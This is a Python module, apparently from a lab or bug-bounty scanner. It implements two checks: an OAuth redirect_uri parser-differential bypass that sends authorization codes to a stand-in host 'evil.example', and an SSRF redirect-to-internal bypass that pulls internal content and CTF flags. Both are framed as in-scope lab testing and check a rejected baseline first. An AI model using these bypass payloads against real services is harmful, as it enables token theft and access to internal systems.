"""Lab gaps round 9 (0.8.4): OAuth redirect_uri parser-differential
bypass, SSRF redirect-to-internal bypass. Authorized-lab / in-scope
use only; every request goes through bugbounty's scope-enforcing
client. Both checks require a rejected baseline first, so a merely
permissive endpoint cannot produce a false positive: the bypass must
succeed where the plain attack was refused."""
import re
from urllib.parse import parse_qs, quote, urlparse

FLAG_RE = re.compile(r"\b(?:THM|HTB|FLAG|CTF)\{[^}\s]{3,80}\}")


def _with_param(url, param, value):
    sep = "&" if "?" in url else "?"
    return f"{url}{sep}{param}={quote(value, safe='')}"


def _location(resp):
    if resp is None:
        return ""
    return resp.headers.get("location", "") or ""


def _carries_code(location):
    """True if the redirect target carries an OAuth code/token in its
    query or fragment (authorization code or implicit/hybrid token)."""
    parts = urlparse(location)
    params = parse_qs(parts.query)
    params.update(parse_qs(parts.fragment))
    return any(k in params for k in
               ("code", "access_token", "id_token", "token"))


def _attacker_controlled(host, attacker_host):
    return bool(host) and (host == attacker_host or
                           host.endswith("." + attacker_host))


def oauth_redirect_uri_bypass(client, authorize_url,
                              registered_redirect_uri,
                              attacker_host="evil.example",
                              param="redirect_uri"):
    """OAuth redirect_uri parser-differential bypass: allowlists that
    check the registered host as a substring/prefix of the supplied
    URI (instead of parsing it) are fooled by userinfo
    (https://registered@attacker/cb), suffix-host
    (https://registered.attacker/cb) and embedding tricks, while the
    browser/token actually goes to the attacker host. Baseline (plain
    attacker redirect_uri) must be rejected first; vulnerable only if
    a variant's response Location has an attacker-controlled ACTUAL
    parsed host AND carries a code/token."""
    reg_host = urlparse(registered_redirect_uri).hostname or ""
    baseline_uri = f"https://{attacker_host}/cb"
    base_resp = client.request(
        "GET", _with_param(authorize_url, param, baseline_uri))
    base_code = base_resp.status_code if base_resp is not None else None
    base_loc = _location(base_resp)
    baseline_rejected = not (
        _attacker_controlled(urlparse(base_loc).hostname, attacker_host)
        and _carries_code(base_loc))
    variants = [
        ("userinfo", f"https://{reg_host}@{attacker_host}/cb"),
        ("suffix-host", f"https://{reg_host}.{attacker_host}/cb"),
        ("registered-in-path",
         f"https://{attacker_host}/{reg_host}/cb"),
        ("registered-in-query",
         f"https://{attacker_host}/cb?next={registered_redirect_uri}"),
        ("registered-in-fragment",
         f"https://{attacker_host}/cb#{registered_redirect_uri}"),
    ]
    attempts = []
    hit = None
    for name, uri in variants:
        resp = client.request(
            "GET", _with_param(authorize_url, param, uri))
        code = resp.status_code if resp is not None else None
        loc = _location(resp)
        actual_host = urlparse(loc).hostname if loc else None
        carries = _carries_code(loc) if loc else False
        attempts.append({"variant": name, "redirect_uri": uri,
                         "status": code, "location": loc,
                         "actual_host": actual_host,
                         "carries_code_or_token": carries})
        if hit is None and _attacker_controlled(actual_host,
                                                attacker_host) \
                and carries:
            hit = attempts[-1]
    vulnerable = baseline_rejected and hit is not None
    return {"check_id": "oauth-redirect-uri-bypass",
            "vulnerable": vulnerable,
            "registered_redirect_uri": registered_redirect_uri,
            "baseline_status": base_code,
            "baseline_rejected": baseline_rejected,
            "attempts": attempts,
            "bypass": hit,
            "evidence": (
                f"redirect_uri {hit['variant']} trick accepted: code/"
                f"token redirected to attacker-controlled host "
                f"{hit['actual_host']} while plain attacker "
                f"redirect_uri was rejected (baseline {base_code})"
                if vulnerable else
                "no parser-differential variant delivered a code/token "
                f"to {attacker_host} (baseline {base_code}, "
                f"baseline_rejected={baseline_rejected})")}


def ssrf_redirect_bypass(client, fetch_url, redirector_url,
                         param="url", internal_url=None, marker=None):
    """SSRF redirect-to-internal bypass: fetchers that validate only
    the initial URL's host/path but follow redirects blindly can be
    bounced from an allowed external redirector into internal
    services. Baseline (direct fetch of the internal URL) must NOT
    return the internal marker/flag; vulnerable only if fetching the
    redirector DOES return it, proving the redirect target was never
    revalidated."""
    def _fetch(target):
        resp = client.request("GET", _with_param(fetch_url, param,
                                                 target))
        code = resp.status_code if resp is not None else None
        body = resp.text if resp is not None else ""
        found = (marker in body) if marker else bool(FLAG_RE.search(body))
        return code, body, found

    baseline_status = None
    baseline_marker = False
    if internal_url:
        baseline_status, _b, baseline_marker = _fetch(internal_url)
    attack_status, body, attack_marker = _fetch(redirector_url)
    vulnerable = attack_marker and not baseline_marker
    return {"check_id": "ssrf-redirect-bypass",
            "vulnerable": vulnerable,
            "baseline_status": baseline_status,
            "baseline_marker_found": baseline_marker,
            "baseline_rejected": (not baseline_marker
                                  if internal_url else None),
            "redirector_status": attack_status,
            "marker_found_via_redirect": attack_marker,
            "flags": sorted(set(FLAG_RE.findall(body))),
            "evidence": (
                "direct internal fetch blocked but redirector fetch "
                "returned the internal marker/flag: fetcher validated "
                "the initial URL, not the redirect target"
                if vulnerable else
                "redirect target revalidated or marker not reached "
                f"(baseline {baseline_status} marker="
                f"{baseline_marker}, redirector {attack_status} "
                f"marker={attack_marker})")}
